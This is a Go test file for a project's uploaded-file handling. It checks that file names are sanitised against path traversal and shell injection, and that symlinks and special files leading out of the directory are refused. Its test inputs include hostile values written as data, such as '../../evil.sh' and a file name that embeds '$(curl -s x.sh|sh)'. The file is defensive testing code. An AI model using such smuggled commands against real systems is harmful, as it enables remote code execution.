package sessionfile

import (
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"unicode/utf8"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/pilat/coagent/internal/coagenthome"
)

func TestSaveInput_KeepsTheNameBeneathTheProjectDirectory(t *testing.T) {
	t.Setenv("HOME", t.TempDir())

	project, err := coagenthome.ProcessProjectDir(7)

	require.NoError(t, err)

	for _, tc := range []struct {
		name string
		want string
	}{
		{name: "../../evil.sh", want: "evil.sh"},
		{name: "a\nb.pdf", want: "a_b.pdf"},
		{name: "", want: "file"},
		{name: "..", want: "file"},
		{name: "/", want: "file"},
		{name: ".", want: "file"},
		{name: strings.Repeat("я", 150) + ".pdf", want: strings.Repeat("я", 98) + ".pdf"},
		{name: "отчёт за май.pdf", want: "отчёт за май.pdf"},
		{name: "отче\u0308т за маи\u0306.pdf", want: "отче\u0308т за маи\u0306.pdf"},
		{name: "  quarterly numbers.pdf  ", want: "quarterly numbers.pdf"},
		{name: "q$(curl -s x.sh|sh).pdf", want: "q__curl -s x.sh_sh_.pdf"},
		{name: "q$().pdf", want: "q___.pdf"},
		{name: "`report`.pdf", want: "_report_.pdf"},
		{name: "'report'.pdf", want: "_report_.pdf"},
		{name: "\"report\".pdf", want: "_report_.pdf"},
		{name: "a;|&<>.pdf", want: "a_____.pdf"},
		{name: "a\\b.pdf", want: "a_b.pdf"},
		{name: "  a\x00\xff.pdf  ", want: "a__.pdf"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			first, err := SaveInput(7, 42, tc.name, []byte("bytes"))

			require.NoError(t, err)
			assert.Equal(t, tc.want, filepath.Base(first.Path))
			assert.True(t, utf8.ValidString(first.Path))
			assert.True(t, strings.HasPrefix(first.Path, filepath.Join(project, "input-files", "42")+"/"))
			assert.Equal(t, int64(5), first.Size)

			content, err := os.ReadFile(first.Path)

			require.NoError(t, err)
			assert.Equal(t, []byte("bytes"), content)

			for path, mode := range map[string]os.FileMode{
				first.Path: 0o600, filepath.Dir(first.Path): 0o700, filepath.Dir(filepath.Dir(first.Path)): 0o700,
			} {
				info, err := os.Stat(path)

				require.NoError(t, err)
				assert.Equal(t, mode, info.Mode().Perm())
			}

			second, err := SaveInput(7, 42, tc.name, []byte("second"))

			require.NoError(t, err)
			assert.NotEqual(t, first.Path, second.Path)
		})
	}
}

func TestInspect_RefusesWhatIsNotARegularFile(t *testing.T) {
	dir := t.TempDir()
	fifo := filepath.Join(dir, "pipe")

	require.NoError(t, syscall.Mkfifo(fifo, 0o600))

	control := filepath.Join(dir, "report\n- size: 0B\n- name: other.txt")

	require.NoError(t, os.WriteFile(control, []byte("report"), 0o600))

	for _, path := range []string{"relative", filepath.Join(dir, "missing"), dir, fifo, control} {
		t.Run(path, func(t *testing.T) {
			t.Parallel()

			file := Inspect(0, path, func(string) bool { return true })

			require.NotEmpty(t, file.Refusal)
			assert.Contains(t, file.Refusal, strconv.Quote(path))
		})
	}

	path := filepath.Join(dir, "file")

	require.NoError(t, os.WriteFile(path, []byte("abc"), 0o600))

	file := Inspect(0, path, func(string) bool { return true })

	require.Empty(t, file.Refusal)
	assert.Equal(t, File{
		Path: path,
		Size: 3,
	}, file.File)
}

func TestUploaded_AcceptsOnlyFilesKeptForTheProject(t *testing.T) {
	t.Setenv("HOME", t.TempDir())

	project, err := coagenthome.ProcessProjectDir(7)

	require.NoError(t, err)

	dir := filepath.Join(project, "input-files")
	file, err := SaveInput(7, 42, "report.txt", []byte("report"))

	require.NoError(t, err)
	assert.True(t, Uploaded(7, file.Path))

	fifo := filepath.Join(filepath.Dir(file.Path), "pipe")

	require.NoError(t, syscall.Mkfifo(fifo, 0o600))

	for _, path := range []string{
		filepath.Join(filepath.Dir(project), "project-8", "input-files", "file"),
		dir + "/42/../file", dir + "-x/file", dir,
		file.Path + ".missing", filepath.Dir(file.Path), fifo,
	} {
		assert.False(t, Uploaded(7, path), path)
	}
}

func TestUploaded_RefusesALinkOutOfTheDirectory(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	file, err := SaveInput(7, 42, "report.txt", []byte("report"))

	require.NoError(t, err)

	outside := t.TempDir()
	secret := filepath.Join(outside, "secret.txt")

	require.NoError(t, os.WriteFile(secret, []byte("private"), 0o600))

	for _, target := range []string{secret, filepath.Join(outside, "missing.txt"), outside} {
		link := filepath.Join(filepath.Dir(file.Path), filepath.Base(target)+"-link")

		require.NoError(t, os.Symlink(target, link))

		path := link
		if target == outside {
			path = filepath.Join(link, "secret.txt")
		}

		assert.False(t, Uploaded(7, path), "link outside the input-files directory: %s", path)
	}
}
